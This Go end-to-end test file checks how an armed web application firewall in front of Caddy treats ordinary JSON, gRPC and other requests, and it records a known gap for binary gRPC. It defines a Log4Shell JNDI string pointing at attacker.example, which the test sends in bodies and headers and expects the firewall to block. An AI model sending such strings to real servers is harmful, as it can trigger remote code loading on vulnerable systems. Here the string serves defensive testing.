//go:build waf_real_caddy

// What an armed WAF does to ordinary traffic (#4053). See waf_real_caddy_test.go
// for how these are run.

package app

import (
	"context"
	"crypto/tls"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/credentials"
	"google.golang.org/grpc/health"
	healthpb "google.golang.org/grpc/health/grpc_health_v1"
	"google.golang.org/grpc/reflection"
	reflectionpb "google.golang.org/grpc/reflection/grpc_reflection_v1"
	"google.golang.org/grpc/status"
)

const jndi = "${jndi:ldap://attacker.example/a}"

type wireRequest struct {
	method, path, contentType, body string
	headers                         []string
}

func (r wireRequest) chunks(host string) []string {
	path := r.path
	if path == "" {
		path = "/"
	}
	head := r.method + " " + path + " HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\n"
	if r.contentType != "" {
		head += "Content-Type: " + r.contentType + "\r\n"
	}
	if r.body != "" || r.contentType != "" {
		head += "Content-Length: " + strconv.Itoa(len(r.body)) + "\r\n"
	}
	for _, h := range r.headers {
		head += h + "\r\n"
	}
	if !strings.Contains(strings.Join(r.headers, "\n"), "Connection:") {
		head += "Connection: close\r\n"
	}
	return []string{head + "\r\n" + r.body}
}

// armedTraffic asserts what an armed WAF must let through and must still block,
// then records what it does to other ordinary requests.
func armedTraffic(t *testing.T, c *realCaddy, hits *atomic.Int64) {
	t.Helper()
	const jsonBody = `{"name":"widget","quantity":3}`
	// One length-prefixed, uncompressed gRPC message.
	const grpcFrame = "\x00\x00\x00\x00\x04\x0a\x02hi"

	allowed := map[string]wireRequest{
		"JSON PUT":             {method: "PUT", contentType: "application/json", body: jsonBody},
		"JSON PATCH":           {method: "PATCH", contentType: "application/json", body: jsonBody},
		"DELETE":               {method: "DELETE"},
		"JSON DELETE":          {method: "DELETE", contentType: "application/json", body: jsonBody},
		"gRPC, empty body":     {method: "POST", contentType: "application/grpc"},
		"gRPC-Web, empty body": {method: "POST", contentType: "application/grpc-web"},
		"gRPC-Web text":        {method: "POST", contentType: "application/grpc-web-text", body: "AAAAAAQKAmhp"},
		"gRPC-Web text+proto":  {method: "POST", contentType: "application/grpc-web-text+proto", body: "AAAAAAQKAmhp"},
	}
	for name, r := range allowed {
		expect(t, c, hits, "armed, "+name, r.chunks(wafWebHost), http.StatusOK, true)
	}

	// KNOWN GAP, pinned so it cannot be mistaken for working: a binary gRPC
	// message is still rejected. The type is allowed (920420), but CRS rule
	// 901340 forces body inspection for types without a body parser, Coraza
	// parses such a body as form data, and its NUL and newline bytes match
	// 920270 and 921150. No CRS setup variable changes that.
	for name, contentType := range map[string]string{
		"gRPC": "application/grpc", "gRPC+proto": "application/grpc+proto",
		"gRPC-Web": "application/grpc-web", "gRPC-Web+proto": "application/grpc-web+proto",
	} {
		r := wireRequest{method: "POST", contentType: contentType, body: grpcFrame}
		expect(t, c, hits, "armed, known gap, binary "+name, r.chunks(wafWebHost), http.StatusForbidden, false)
	}

	// The widened policy is only the lists: the rules still apply.
	blocked := map[string]wireRequest{
		"Log4Shell in a JSON PUT body":  {method: "PUT", contentType: "application/json", body: `{"a":"` + jndi + `"}`},
		"Log4Shell in a JSON PATCH":     {method: "PATCH", contentType: "application/json", body: `{"a":"` + jndi + `"}`},
		"Log4Shell header on DELETE":    {method: "DELETE", headers: []string{"X-Api-Version: " + jndi}},
		"Log4Shell header on gRPC":      {method: "POST", contentType: "application/grpc", headers: []string{"X-Api-Version: " + jndi}},
		"Log4Shell in a gRPC body":      {method: "POST", contentType: "application/grpc", body: jndi},
		"unlisted method (rule 911100)": {method: "PROPFIND"},
		"unlisted type (rule 920420)":   {method: "POST", contentType: "application/x-unlisted", body: "x"},
	}
	for name, r := range blocked {
		expect(t, c, hits, "armed, "+name, r.chunks(wafWebHost), http.StatusForbidden, false)
	}

	// Recorded, not asserted: other ordinary requests, and what is not seen.
	for _, r := range []struct {
		name string
		wireRequest
	}{
		{"JSON merge patch", wireRequest{method: "PATCH", contentType: "application/merge-patch+json", body: jsonBody}},
		{"JSON patch", wireRequest{method: "PATCH", contentType: "application/json-patch+json", body: `[]`}},
		{"JSON:API", wireRequest{method: "POST", contentType: "application/vnd.api+json", body: jsonBody}},
		{"CloudEvents", wireRequest{method: "POST", contentType: "application/cloudevents+json", body: jsonBody}},
		{"CSP report", wireRequest{method: "POST", contentType: "application/csp-report", body: jsonBody}},
		{"NDJSON", wireRequest{method: "POST", contentType: "application/x-ndjson", body: "{}\n"}},
		{"GraphQL", wireRequest{method: "POST", contentType: "application/graphql", body: "{ a }"}},
		{"plain text", wireRequest{method: "POST", contentType: "text/plain;charset=UTF-8", body: "hello"}},
		{"octet stream", wireRequest{method: "PUT", contentType: "application/octet-stream", body: "abc"}},
		{"protobuf", wireRequest{method: "POST", contentType: "application/x-protobuf", body: "\x0a\x02hi"}},
		{"Connect", wireRequest{method: "POST", contentType: "application/connect+proto", body: grpcFrame}},
		{"image upload", wireRequest{method: "PUT", contentType: "image/png", body: "\x89PNG"}},
		{"git smart HTTP", wireRequest{method: "POST", contentType: "application/x-git-upload-pack-request", body: "0000"}},
		{"PUT of a .conf path", wireRequest{method: "PUT", path: "/files/app.conf", contentType: "application/json", body: jsonBody}},
		{"method override header", wireRequest{method: "POST", contentType: "application/json", body: jsonBody, headers: []string{"X-HTTP-Method-Override: PUT"}}},
		{"gzip request body", wireRequest{method: "POST", contentType: "application/json", body: "\x1f\x8b", headers: []string{"Content-Encoding: gzip"}}},
		{"binary multipart upload", wireRequest{method: "POST", contentType: "multipart/form-data; boundary=b",
			body: "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.png\"\r\nContent-Type: image/png\r\n\r\n\x89PNG\r\n\x00\x00\r\n--b--\r\n"}},
		{"WebSocket upgrade", wireRequest{method: "GET", headers: []string{
			"Connection: Upgrade", "Upgrade: websocket", "Sec-WebSocket-Version: 13", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ=="}}},
	} {
		before := hits.Load()
		got := c.send(t, wafWebHost, r.chunks(wafWebHost))
		t.Logf("recorded, %s: status %d, reached backend %v", r.name, got, hits.Load() > before)
	}
}

// startGRPCServer is a cleartext HTTP/2 gRPC upstream with a unary and a
// server-streaming method (health) and a bidirectional one (reflection).
func startGRPCServer(t *testing.T) (ip string, port int) {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	s := grpc.NewServer()
	healthpb.RegisterHealthServer(s, health.NewServer())
	reflection.Register(s)
	go func() { _ = s.Serve(l) }()
	t.Cleanup(s.Stop)
	addr := l.Addr().(*net.TCPAddr)
	return addr.IP.String(), addr.Port
}

// grpcResult is what real gRPC over TLS and HTTP/2 got through the gRPC route.
type grpcResult struct {
	unary, serverStream, bidi codes.Code
}

// realGRPC makes a unary call, a server stream and a bidirectional stream.
func realGRPC(t *testing.T, c *realCaddy, step string) grpcResult {
	t.Helper()
	conn, err := grpc.NewClient("passthrough:///"+c.tlsAddr,
		// The certificate comes from this process's own throwaway CA.
		grpc.WithTransportCredentials(credentials.NewTLS(&tls.Config{ServerName: wafRPCHost, InsecureSkipVerify: true})), //nolint:gosec
		grpc.WithAuthority(wafRPCHost))
	if err != nil {
		t.Fatalf("grpc client: %v", err)
	}
	defer conn.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	within := func(d time.Duration) context.Context {
		sub, stop := context.WithTimeout(ctx, d)
		t.Cleanup(stop)
		return sub
	}
	healthClient := healthpb.NewHealthClient(conn)
	var out grpcResult

	_, err = healthClient.Check(within(30*time.Second), &healthpb.HealthCheckRequest{}, grpc.WaitForReady(true))
	out.unary = status.Code(err)

	watch, err := healthClient.Watch(within(10*time.Second), &healthpb.HealthCheckRequest{})
	if err == nil {
		_, err = watch.Recv()
	}
	out.serverStream = status.Code(err)

	// A bidirectional stream waits for a reply while the request is still open.
	stream, err := reflectionpb.NewServerReflectionClient(conn).ServerReflectionInfo(within(8 * time.Second))
	if err == nil {
		err = stream.Send(&reflectionpb.ServerReflectionRequest{
			MessageRequest: &reflectionpb.ServerReflectionRequest_ListServices{},
		})
	}
	if err == nil {
		_, err = stream.Recv()
	}
	out.bidi = status.Code(err)

	t.Logf("%s, real gRPC: unary %s, server stream %s, bidirectional %s", step, out.unary, out.serverStream, out.bidi)
	return out
}
